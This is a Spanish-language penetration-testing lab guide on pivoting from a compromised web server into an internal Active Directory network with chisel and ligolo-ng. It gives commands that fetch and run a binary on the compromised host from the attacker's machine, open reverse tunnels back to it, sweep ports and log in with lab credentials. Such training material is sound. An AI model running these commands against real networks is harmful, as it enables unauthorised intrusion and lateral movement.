# Guía 04 · Pivoting y Tunneling

Has comprometido `web01` y descubierto que tiene una segunda interfaz en `172.16.50.0/24` (la **red corporativa** con el Active Directory). Tu Kali **no** llega ahí directamente. El **pivoting** convierte a web01 en tu puente.

```bash
# desde tu Kali: sin ruta a la red interna
nxc smb 172.16.50.10        # cuelga / falla -> no hay acceso directo
```

Verás dos técnicas modernas: **chisel** y **ligolo-ng**. Ambas crean un túnel por el que enrutas todas tus herramientas.

---

## Técnica A — Chisel (SOCKS reverso) ⭐

Idea: tu Kali corre el **servidor** chisel; web01 corre el **cliente**, que conecta de vuelta y abre un **proxy SOCKS** en tu Kali. Luego usas **proxychains** para atravesarlo.

```
 [Kali] chisel server --reverse   ◄──── conexión ────  [web01] chisel client R:socks
   SOCKS en 127.0.0.1:1080
        │
        └── proxychains ──► 172.16.50.0/24 (dc01, files01)
```

### 1. Servidor en tu Kali
```bash
chisel server -p 9000 --reverse &
```

### 2. Sube chisel a web01
web01 no tiene chisel; lo subes tú. Sírvelo desde tu Kali y descárgalo con tu RCE/shell:
```bash
# Kali (en /opt/tools está el binario):
cd /opt/tools && python3 -m http.server 8000
# en web01:
curl -s http://10.10.20.5:8000/chisel -o /tmp/chisel && chmod +x /tmp/chisel
```

### 3. Cliente en web01 (SOCKS reverso)
```bash
/tmp/chisel client 10.10.20.5:9000 R:socks
```
`R:socks` crea un proxy SOCKS **reverso** que aparece en tu Kali en **127.0.0.1:1080**.

### 4. Comprueba y usa
```bash
# Kali
ss -lnt | grep 1080                          # LISTEN
proxychains4 nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!'
```

---

## Técnica B — ligolo-ng (túnel por interfaz, sin proxychains)

`ligolo-ng` crea una **interfaz de red** (`ligolo`) en tu Kali por la que enrutas la red interna como si tuvieras acceso nativo (no necesitas proxychains). Muy cómodo para nmap con SYN, etc.

### 1. Proxy en tu Kali
```bash
sudo ip tuntap add user root mode tun ligolo
sudo ip link set ligolo up
/opt/tools/ligolo-proxy -selfcert
```
### 2. Agent en web01
```bash
# sube /opt/tools/ligolo-agent a web01 (igual que chisel) y:
/tmp/ligolo-agent -connect 10.10.20.5:11601 -ignore-cert
```
### 3. En la consola de ligolo (Kali)
```
session            # selecciona el agente
start              # inicia el túnel
# en OTRA terminal de Kali, añade la ruta a la red interna:
sudo ip route add 172.16.50.0/24 dev ligolo
```
Ahora **cualquier herramienta** llega a `172.16.50.0/24` directamente:
```bash
nmap -sV 172.16.50.10          # ¡sin proxychains!
nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!'
```

---

## proxychains: reglas de oro

Tu Kali ya tiene `/etc/proxychains4.conf` apuntando a `socks5 127.0.0.1 1080` (lo que deja chisel). Al usarlo con nmap:

```bash
proxychains4 nmap -sT -Pn -p 22,80,88,389,445 172.16.50.10 172.16.50.20
```
- Usa **`-sT`** (TCP connect) y **`-Pn`**: SYN scan (`-sS`), ping y UDP **no** pasan por SOCKS.
- Va **lento**: escanea puertos concretos, nunca `-p-` por el túnel.

---

## Escanear la red interna desde el pivote

Antes de montar el túnel, ya puedes barrer la interna **desde web01** (que sí la ve):
```bash
# en web01 (usa bash, no sh):
for i in 10 20; do
  timeout 1 bash -c "echo > /dev/tcp/172.16.50.$i/445" 2>/dev/null && echo "172.16.50.$i:445 abierto"
done
```
Encontrarás `172.16.50.10` (dc01, SMB) y `172.16.50.20` (files01, SMB/SSH).

---

## Doble pivote (concepto OSCP)

Si desde la red corp descubrieras una **tercera** red solo visible por files01, repetirías el proceso: montas un segundo agente/cliente en files01 que sale por el primer túnel. Con **ligolo** se hace añadiendo otra ruta; con **chisel** encadenas otro SOCKS. En este lab no es necesario, pero es el patrón que el examen puede pedir.

---

## Verificación del pivote (lo que deberías lograr)

```bash
proxychains4 nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!'   # [+] corp.local\svc_web
proxychains4 smbclient -L //172.16.50.10/ -U 'corp.local\svc_web%Webpass123!'
proxychains4 ssh mrossi@172.16.50.20
```

➡️ Con el túnel montado, empieza el asalto al dominio: [Guía 05 · Active Directory](05-active-directory.md).

> A partir de aquí, **antepón `proxychains4`** a cada comando contra `172.16.50.x` (o usa ligolo y omítelo).
